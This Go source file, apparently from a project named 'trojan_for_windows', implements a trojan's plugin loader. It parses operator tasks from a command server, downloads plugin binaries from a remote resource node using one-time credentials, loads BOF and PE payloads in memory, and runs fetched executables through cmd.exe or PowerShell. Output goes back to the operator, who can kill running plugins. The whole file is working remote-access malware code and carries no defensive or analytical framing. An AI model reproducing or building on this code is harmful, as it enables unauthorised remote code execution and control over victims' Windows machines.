package core

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"golang.org/x/text/encoding/simplifiedchinese"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"time"
	"trojan_for_windows/config"
	"trojan_for_windows/tools"
)

// DownPlugin 从文件节点拉取插件二进制并落地到 tempname。
//
// 插件固定走 WebSocket 数据面（RAPI[1]）：与文件收发的编译期传输选择无关，
// 但帧协议是同一套（tools/fsproto.go）。
func DownPlugin(server string, credential string, tempname string) string {
	client, err := newFSClient(fsTransportWS, resourceAddr(server), config.RAPI[1])
	if err != nil {
		return "文件传输失败\n" + err.Error()
	}
	defer client.close()

	// 凭据握手：凭据即握手首帧的加密密钥，文件节点命中后签发一次性会话密钥。
	if err := client.handshake(credential, tools.FSOpPull); err != nil {
		return "文件传输失败\n" + err.Error()
	}

	// 落地文件只打开一次，句柄不随分片数增长；
	// 首次写入才打开并截断（O_TRUNC），避免传输尚未开始就破坏同名文件。
	out, err := os.OpenFile(tempname, os.O_WRONLY|os.O_CREATE|os.O_TRUNC, 0600)
	if err != nil {
		return "文件传输失败\n" + err.Error()
	}
	defer out.Close()

	if err := client.pullObject(out, client.totalSize()); err != nil {
		return "文件传输失败\n" + err.Error()
	}
	return "true"
}

// 插件加载器
// 插件加载器
//
// 任务内容格式（由服务中心按资源中心选择拼好）：
//
//	资源中心地址|临时拉取凭据|文件类型|执行方式|参数
func LoadPlugin(newkey string, task_type string, task_time int64, contents string) {
	rst := "加载成功！"
	parts := strings.SplitN(contents, "|", 5)
	if len(parts) < 5 {
		TaskRetInfo(newkey, "插件任务参数错误", task_time)
		return
	}
	server, credential, filetype, executor, param := parts[0], parts[1], parts[2], parts[3], parts[4]

	if filetype == "bof" {
		// BOF 走内存加载：executor 段承载入口符号，param 段承载 base64 参数。
		TaskRetInfo(newkey, runBOF(server, credential, executor, param), task_time)
		return
	}
	if filetype == "pe" {
		// bof-pe：整 PE 映像内存加载，executor 段承载入口导出名。
		TaskRetInfo(newkey, runPE(server, credential, executor, param), task_time)
		return
	}

	tempname := getTempPath(filetype)
	// 无论下载成功还是失败都清理落地文件：失败时磁盘上可能已写入部分内容。
	defer os.Remove(tempname)
	result_down := DownPlugin(server, credential, tempname)
	if result_down != "true" {
		rst = result_down
	} else {
		switch executor {
		case "shellcode":
			rst = "该插件执行方式已不再支持（新架构下编译只在端点侧进行）"
		default:
			rst = runPlugin(tempname, filetype, executor, param)
		}
	}
	TaskRetInfo(newkey, rst, task_time)
}

// getTempPath 生成插件的落地路径：后端进程可写的临时目录 + 不可预测的文件名。
//
// 落地目录不用 C:\Windows\Temp 这类公共可写目录，文件名也不用可猜测的短随机数：
// 公共可写目录加可预测名字，意味着别的进程可以提前占住同名文件等后门去执行。
func getTempPath(filetype string) string {
	name := randomTempName()
	if strings.EqualFold(filetype, "exe") {
		name += ".exe"
	}
	return filepath.Join(os.TempDir(), name)
}

// randomTempName 生成 16 位十六进制随机名。
func randomTempName() string {
	var b [8]byte
	if _, err := rand.Read(b[:]); err != nil {
		// 熵源不可用时的兜底：时间戳加进程号，仍不可预测到能被抢占的程度。
		return strconv.FormatInt(time.Now().UnixNano(), 16) + strconv.Itoa(os.Getpid())
	}
	return hex.EncodeToString(b[:])
}

// runPlugin 按执行方式运行落盘插件二进制，输出按 GBK 转 UTF8。
//
// 插件不限时（生命周期由操作员经 0xAB kill 治理），输出受 512 KiB 上限约束。
// 登记进运行中插件表，kill 经 ctx 取消终止子进程。
func runPlugin(tempname, filetype, executor, param string) string {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	var cmd *exec.Cmd
	switch executor {
	case "cmd":
		cmd = exec.CommandContext(ctx, "cmd.exe", "/c", "\""+tempname+" "+param+"\"")
	case "powershell":
		cmd = exec.CommandContext(ctx, "powershell.exe", "/c", "\""+tempname+" "+param+"\"")
	default:
		cmd = exec.CommandContext(ctx, tempname, param)
	}
	stdout := newLimitedBuffer(pluginOutputLimit)
	stderr := newLimitedBuffer(pluginOutputLimit)
	cmd.Stdout = stdout
	cmd.Stderr = stderr

	run := registerPlugin(filetype, executor, func() bool { cancel(); return true },
		func() (string, int) { return "running", stdout.Len() })
	defer unregisterPlugin(run.id)

	if err := cmd.Start(); err != nil {
		return err.Error() + pluginIDNote(run.id)
	}
	err := cmd.Wait()
	if ctx.Err() == context.Canceled {
		msg := "插件已被操作员强制终止"
		if s := strings.TrimSpace(stdout.String()); s != "" {
			msg += "\n" + s
		}
		if s := strings.TrimSpace(stderr.String()); s != "" {
			msg += "\n" + s
		}
		if stdout.Truncated() || stderr.Truncated() {
			msg += "\n[输出超过 512 KiB 上限，已截断]"
		}
		return msg + pluginIDNote(run.id)
	}
	if err != nil {
		msg := err.Error()
		if s := strings.TrimSpace(stderr.String()); s != "" {
			msg += "\n" + s
		}
		return msg + pluginIDNote(run.id)
	}
	output_utf8, err_gbk := simplifiedchinese.GBK.NewDecoder().Bytes(stdout.Bytes())
	if err_gbk != nil {
		return "命令执行成功但编码转换错误！" + pluginIDNote(run.id)
	}
	text := string(output_utf8)
	if stdout.Truncated() {
		text += "\n[输出超过 512 KiB 上限，已截断]"
	}
	return text + pluginIDNote(run.id)
}
